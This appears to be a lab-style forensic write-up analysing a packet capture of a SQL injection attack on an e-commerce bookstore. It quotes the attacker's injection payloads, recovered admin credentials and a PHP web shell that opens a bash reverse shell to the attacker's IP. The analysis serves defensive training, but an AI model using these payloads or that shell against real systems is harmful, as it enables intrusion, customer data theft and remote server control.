# 🔍 Incident Report: BookWorld Breach

## 📋 Incident Summary 

**Affected Organization:** BookWorld (E-Commerce Bookstore)  
**Target Infrastructure:** `73.124.22.98` (`bookworldstore.com`)  
**Evidence Source:** `WebCase.pcap` (Perimeter Network Packet Capture)  

### Incident Background
Late in the evening, BookWorld's Security Operations Center (SOC) detected an anomalous spike in database query volume and web server CPU utilization. Preliminary triage indicated potential unauthorized database activity and suspicious inbound HTTP traffic, prompting an immediate packet-level forensic investigation to determine the root cause, scope of data exposure, and extent of system compromise.

---

## 🕵️‍♂️ Forensic Analysis & Attack Reconstruction

### Phase 1: Threat Actor Identification & Attribution

#### 1. Identifying the Source IP Address
Analysis of endpoint communication statistics in `WebCase.pcap` (`Statistics → Conversations → IPv4`) revealed an external IP address, **`111.224.250.131`**, generating an unusually high volume of packets and byte transfers directed at BookWorld's production web server (`73.124.22.98`):

![Conversations Analysis](images/01_conversations.jpg)<br>
*Figure 1: IPv4 conversation statistics highlighting abnormal traffic volume from `111.224.250.131`.*

Isolating traffic between the external host and the web server confirmed automated, high-frequency HTTP GET requests attempting injection payloads:
```wireshark
ip.addr == 111.224.250.131 && ip.addr == 73.124.22.98
```

![Filtered Traffic](images/02_attacker_traffic.jpg)<br>
*Figure 2: Packet capture isolate showing automated injection probes originating from `111.224.250.131`.*

---

#### 2. Geolocation & Origin Attribution
Threat intelligence enrichment via **IPinfo** mapped **`111.224.250.131`** to **Shijiazhuang, Hebei, China**—a geographic region outside BookWorld's legitimate customer and administrative operating footprint, confirming the traffic as unauthorized external activity:

![IP Geolocation Lookup](images/03_ip_geolocation.jpg)<br>
*Figure 3: IPinfo threat intelligence lookup attributing `111.224.250.131` to Shijiazhuang, Hebei, China.*

---

### Phase 2: Exploitation & Database Exfiltration

#### 3. Targeted Application Component (`search.php`)
Filtering inbound HTTP requests from `111.224.250.131` for server-side scripts revealed sustained automated probing (consistent with `sqlmap` signatures) targeting **`search.php`**:
```wireshark
ip.src == 111.224.250.131 && http.request.uri contains ".php"
```

![Vulnerable PHP Script](images/04_vulnerable_script.jpg)<br>
*Figure 4: HTTP request logs confirming repeated automated targeting of `search.php`.*

---

#### 4. Initial SQL Injection Probe
Reconstructing the earliest malicious session (`tcp.stream eq 36`, Packet `357`) identified the threat actor's initial boolean-based SQL injection test against the search parameter:
```wireshark
ip.addr == 111.224.250.131 && http contains "search.php"
```

![Initial SQLi Stream](images/05_first_sqli_stream.jpg)<br>
*Figure 5: TCP Stream 36 capturing the initial URL-encoded SQL injection test.*

Decoding the URL-encoded payload (`%20`) confirmed the injected logic:
```text
/search.php?search=book and 1=1; -- -
```

![URL Decoded First SQLi](images/06_first_sqli_decoded.jpg)<br>
*Figure 6: Plaintext representation of the initial SQL injection payload.*

---

#### 5. Backend Database Enumeration
To identify requests that successfully extracted backend data, traffic was filtered for `HTTP 200 OK` responses sent to the attacker (`ip.dst == 111.224.250.131 and http.response.code == 200`). Packet `1525` exhibited an abnormal response length (`469` bytes), indicating returned database content:

![HTTP 200 Responses Filter](images/07_http_200_responses.png)<br>
*Figure 7: Filtering HTTP 200 OK responses to isolate successful data extraction events.*

Inspecting `tcp.stream eq 151` revealed a `UNION`-based SQL injection querying `INFORMATION_SCHEMA.SCHEMATA`. The web server's response exposed the internal database schemas wrapped within delimiter strings (`qxvbq...qvpjq`), confirming the presence of **`bookworld_db`**:

![Database Enumeration Stream](images/08_db_enum_stream.png)<br>
*Figure 8: TCP Stream 151 showing the UNION SELECT query and leaked schema names.*

URL-decoding the request URI recovered the exact enumeration payload:
```text
/search.php?search=book' UNION ALL SELECT NULL,CONCAT(0x7178766271,JSON_ARRAYAGG(CONCAT_WS(0x7a76676a636b,schema_name)),0x7176706a71) FROM INFORMATION_SCHEMA.SCHEMATA-- -
```

![URL Decoded DB Payload](images/09_db_enum_decoded.png)<br>
*Figure 9: Decoded UNION-based SQL injection payload used to enumerate database schemas.*

---

#### 6. Exfiltration of Customer Records (`bookworld_db.customers`)
Filtering HTTP traffic (`http contains "bookworld_db"')
referencing `bookworld_db` and reconstructing `tcp.stream eq 162` confirmed that the threat actor queried and exfiltrated the **`customers`** table (`bookworld_db.customers`), compromising sensitive customer PII including full names, email addresses, physical addresses, and phone numbers:

![Customers Table Exfiltration](images/10_customers_table_dump.png)<br>
*Figure 10: TCP Stream 162 evidencing full exfiltration of the `bookworld_db.customers` table.*

---

### Phase 3: Privilege Escalation & Post-Exploitation

#### 7. Unauthorized Access to `/admin/`
Filtering the capture for HTTP `POST` requests (`http.request.method == POST`) revealed that the threat actor discovered and pivoted to BookWorld's restricted administrative portal at **`/admin/`**.

---

#### 8. Administrative Credential Compromise
Inspecting `tcp.stream eq 647` captured a `POST` authentication request to `/admin/login.php` containing `username=admin&password=admin123%21`. The server returned an `HTTP/1.1 302 Found` redirect to `index.php`, confirming valid administrative login:

![Admin Login Stream](images/11_admin_login_stream.png)<br>
*Figure 11: TCP Stream 647 capturing the successful login POST request and 302 redirect.*

Decoding the URL-encoded character (`%21`) confirmed the compromised administrative credentials as **`admin:admin123!`**:

![Decoded Credentials](images/12_decoded_credentials.png)<br>
*Figure 12: Plaintext administrative credentials recovered from the authentication stream.*

---

#### 9. Malicious Web Shell Deployment & Remote Code Execution (RCE)
Examining subsequent `POST` activity inside the admin portal (`http.request.method == POST`) (`tcp.stream eq 650`) revealed a `multipart/form-data` upload request sent to `/admin/index.php`. The attacker uploaded a malicious PHP web shell (**`NVri2vhp.php`**) containing a bash reverse shell payload configured to connect back to `111.224.250.131` on port `443`:
```php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/111.224.250.131/443 0>&1'"); ?>
```

![Web Shell Upload](images/13_webshell_upload.png)<br>
*Figure 13: TCP Stream 650 showing the `multipart/form-data` upload of `NVri2vhp.php`.*

---

## 🎯 Conclusion

The forensic investigation confirmed a full-chain intrusion against BookWorld's production web server (`73.124.22.98`) originating from **`111.224.250.131`**. The threat actor exploited an unpatched SQL injection vulnerability in **`search.php`** to enumerate the backend database and exfiltrate sensitive customer records from **`bookworld_db.customers`**. Leveraging compromised administrative credentials (**`admin:admin123!`**), the attacker authenticated into the **`/admin/`** portal and uploaded a malicious PHP reverse shell (**`NVri2vhp.php`**), establishing remote code execution over port `443`. Immediate containment—including blocking `111.224.250.131`, removing `NVri2vhp.php`, rotating all administrative passwords, and parameterizing SQL queries in `search.php`—is required to remediate the compromise.
